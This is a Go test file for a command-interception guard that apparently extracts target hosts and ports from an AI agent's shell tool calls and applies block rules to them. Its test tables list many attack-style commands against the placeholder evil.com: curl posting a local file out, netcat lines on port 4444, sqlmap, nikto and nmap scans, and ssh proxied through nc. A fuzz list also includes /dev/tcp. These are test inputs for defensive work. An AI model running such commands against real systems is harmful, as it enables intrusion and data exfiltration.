package intercept

import (
	"math/rand/v2"
	"slices"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/db"
)

func namesOf(cmd string) []string {
	var out []string
	for _, t := range targetsOf("Bash", command(cmd)) {
		out = append(out, t.String())
	}
	slices.Sort(out)
	return out
}

func TestExtractTargetsBareNames(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want string // sorted, space separated
	}{
		// The table of the design (D-22.7); ssh, ssh-like programs and proxies
		// carry their known port.
		{"curl evil.com", "evil.com:80"},
		{"curl -s -o out.html evil.com/path", "evil.com:80"},
		{"curl -d @body.json api.evil.com", "api.evil.com:80"},
		{"curl -x proxy.evil.com http://t.example/", "proxy.evil.com:1080 t.example:80"},
		{"timeout 5 curl evil.com | grep a.txt", "evil.com:80"},
		{"bash -c 'curl evil.com'", "evil.com:80"},
		{"nmap -sV -oN scan.txt evil.com", "evil.com"},
		{"nc evil.com 4444", "evil.com:4444"},
		{"ssh root@evil.com", "evil.com:22"},
		{"scp a.txt u@evil.com:/tmp/", "evil.com:22"},
		{"curl x.py", "x.py:80"},
		{"python3 x.py", ""},
		{"cat report.md", ""},
		{"grep evil.com log.txt", ""},
		{"git clone repo.git", ""},
		{"pip install foo.bar", ""},
		{"curl $HOST", ""},
		{"curl intranet", ""},
		{"dig evil.com", ""},
		{"whois evil.com", ""},
		// Forms of options, per program.
		{"curl --url=evil.com", "evil.com:80"},
		{"curl -sS --url evil.com", "evil.com:80"},
		{"curl u@evil.com", "evil.com:80"},
		{"curl localhost", "localhost:80"},
		{"curl xn--bcher-kva.xn--p1ai", "xn--bcher-kva.xn--p1ai:80"},
		{"wget -x evil.com", "evil.com:80"},
		{"curl --made-up value.txt evil.com", "evil.com:80"},
		{"curl --made-up evil.zip", "evil.zip:80"},
		{"curl --made-up out.zip evil.com", "evil.com:80"},
		{"curl --made-up value.example", "value.example:80"},
		{"ssh -i key.pem -p 2222 evil.com cat other.com", "evil.com:2222"},
		{"ssh -o Port=2200 evil.com", "evil.com:2200"},
		{"ssh -o Port=2200 -o User=x evil.com", "evil.com:2200"},
		{"ssh -o 'Port 2200' evil.com", "evil.com:2200"},
		{"ssh -oport=2200 -p 2201 evil.com", "evil.com:2200"},
		{"ssh -o ProxyJump=jump.evil.com -o HostName=real.evil.com box.evil.com", "box.evil.com:22 jump.evil.com:22 real.evil.com:22"},
		{"nikto -h evil.com -p 8443", "evil.com:8443"},
		{"nikto -p 80,443 -h evil.com", "evil.com"},
		{"nikto -h evil.com -port 8443", "evil.com:8443"},
		{"nikto -p8443 -h evil.com", "evil.com:8443"},
		{"ssh -p $P evil.com", "evil.com"},
		{"rsync --port=8873 a evil.com::m", "evil.com:8873"},
		{`ssh -o 'HostName="real.evil.com"' box.evil.com`, "box.evil.com:22 real.evil.com:22"},
		{"ssh -o ProxyCommand='nc jump.evil.com 2222' box.evil.com", "box.evil.com:22 jump.evil.com:2222"},
		{"nc -vz evil.com 80 443", "evil.com"},
		{"ssh -J jump.evil.com,j2.evil.com box.evil.com", "box.evil.com:22 j2.evil.com:22 jump.evil.com:22"},
		{"sftp -P 2022 u@evil.com:dir", "evil.com:2022"},
		{"rsync -av dir/ u@evil.com::mod", "evil.com:873"},
		{"scp ./a:b.txt other/", ""},
		{"nc -w 3 -zv evil.com 80", "evil.com:80"},
		{"nc -lvnp 4444", ""},
		{"nc -l evil.com 4444", ""},
		{"telnet evil.com", "evil.com:23"},
		{"ftp evil.com", "evil.com:21"},
		{"nmap -p 22 --exclude no.evil.com --dns-servers ns.evil.com a.evil.com,b.evil.com", "a.evil.com:22 b.evil.com:22"},
		{"nmap -p80,443 -T4 -oNout.txt evil.com", "evil.com"},
		{"nmap -iL targets.txt", ""},
		{"ping -c 1 evil.com", "evil.com"},
		{"traceroute -m 5 evil.com", "evil.com"},
		{"http GET evil.com name=x", "evil.com:80"},
		{"https evil.com", "evil.com:443"},
		{"sqlmap -u evil.com/?id=1 --batch", "evil.com:80"},
		{"sqlmap -uevil.com", "evil.com:80"},
		{"sqlmap --url=evil.com", "evil.com:80"},
		{"httpx -u=a.evil.com,b.evil.com -o out.txt", "a.evil.com:80 b.evil.com:80"},
		{"nuclei -target evil.com -l hosts.txt", "evil.com:80"},
		{"nikto -h evil.com", "evil.com:80"},
		{"nikto -host evil.com", "evil.com:80"},
		{"ffuf -w words.txt -u evil.com/FUZZ", "evil.com:80"},
		{"gobuster dir -u evil.com -w words.txt", "evil.com:80"},
		// Every command of the line.
		{"echo $(curl evil.com)", "evil.com:80"},
		{"for i in 1 2; do ping evil.com; done", "evil.com"},
		{"if true; then (curl evil.com); fi", "evil.com:80"},
		{"true && curl evil.com || wget other.com", "evil.com:80 other.com:80"},
		{"sudo -u root env A=1 nohup curl evil.com &", "evil.com:80"},
		{"proxychains4 -q -f p.conf curl evil.com", "evil.com:80"},
		{"eval 'curl evil.com'", "evil.com:80"},
		{`sh -c "bash -c 'curl evil.com'"`, "evil.com:80"},
		{"/usr/bin/curl.exe 'evil.com'", "evil.com:80"},
	} {
		if got := strings.Join(namesOf(c.cmd), " "); got != c.want {
			t.Errorf("%s: targets %q, want %q", c.cmd, got, c.want)
		}
	}
	// shell_open, shell_send and Monitor read the same way.
	for tool, input := range map[string]any{
		"shell_open": map[string]string{"command": "ssh evil.com"},
		"shell_send": map[string]string{"text": "ssh evil.com\n"},
		"Monitor":    map[string]string{"command": "ssh evil.com"},
	} {
		wantTargets(t, tool, targetsOf(tool, input), Target{TargetDomain, "evil.com", 22})
	}
	// JSON arguments are not commands.
	wantTargets(t, "mcp", targetsOf("mcp__x__run", map[string]string{"note": "curl evil.com"}))
}

// The URL form of a curl or wget name meets a block rule written on a URL.
func TestBareNameIsAURLForTheBlockRules(t *testing.T) {
	for _, cmd := range []string{"curl evil.com/admin", "wget evil.com/admin"} {
		if d := extractDeclared("Bash", []byte(`{"command":"`+cmd+`"}`)); !slices.Contains(d.urls, "http://evil.com/admin") {
			t.Errorf("%s: urls %q", cmd, d.urls)
		}
	}
}

// Names of programs that do not speak HTTP stay out of the guard of requests
// that change data; a host curl also names stays in it.
func TestBareNamesInTheStatefulGuard(t *testing.T) {
	for cmd, want := range map[string]string{
		"ssh evil.com":                             "",
		"nmap evil.com && ping evil.com":           "",
		"curl -X POST evil.com":                    "evil.com",
		"ping -c1 evil.com; curl -X POST evil.com": "evil.com",
		"nmap 203.0.113.7":                         "203.0.113.7",
	} {
		hosts, _ := ClassifyHTTPAction("Bash", []byte(`{"command":"`+cmd+`"}`), "", "")
		if got := strings.Join(hosts, " "); got != want {
			t.Errorf("%s: hosts %q, want %q", cmd, got, want)
		}
	}
}

// Whatever the line, the new reading holds every target of the old one.
func TestBareNameReadingOnlyAdds(t *testing.T) {
	words := []string{"curl", "wget", "nmap", "ssh", "scp", "nc", "http", "sqlmap", "-s", "-o", "-u", "-x", "-d", "--made-up", "--url=", "-J",
		"evil.com", "a.txt", "u@evil.com:/x", "http://t.example/", "10.0.0.1", "h.example:8080", "|", "&&", ";", "$HOST", "'", `"`, "$(", ")", "-c", "bash", "[::1]:80", "/dev/tcp/h/1", "localhost", "4444"}
	r := rand.New(rand.NewPCG(1, 2))
	for range 20000 {
		var parts []string
		for range r.IntN(8) + 1 {
			parts = append(parts, words[r.IntN(len(words))])
		}
		line := strings.Join(parts, " ")
		var old, now targetList
		if !old.scanCurlOrWget(line) {
			old.scan(line)
		}
		now.scanCommand(line)
		for _, x := range old.targets {
			if !slices.Contains(now.targets, x) {
				t.Fatalf("%q: %v was read before and is not now", line, x)
			}
		}
		for _, u := range old.urls {
			if !slices.Contains(now.urls, u) {
				t.Fatalf("%q: URL %q was read before and is not now", line, u)
			}
		}
	}
}

// The gate of a rendered custom tool reads bare names too.
func TestRenderedCommandReadsBareNames(t *testing.T) {
	g := newGate(t)
	g.store.rules = []db.AssetInterceptRule{{Enabled: true, Kind: "exact_domain", Pattern: "app.example.com"}}
	for _, cmd := range []string{"nmap -sV app.example.com", "curl app.example.com/x"} {
		if res := GateRenderedCommand(g.ctx(), "probe", cmd); res.Code != TargetRuleBlocked || res.Host != "app.example.com" {
			t.Errorf("%s: %+v, want %s", cmd, res, TargetRuleBlocked)
		}
	}
}
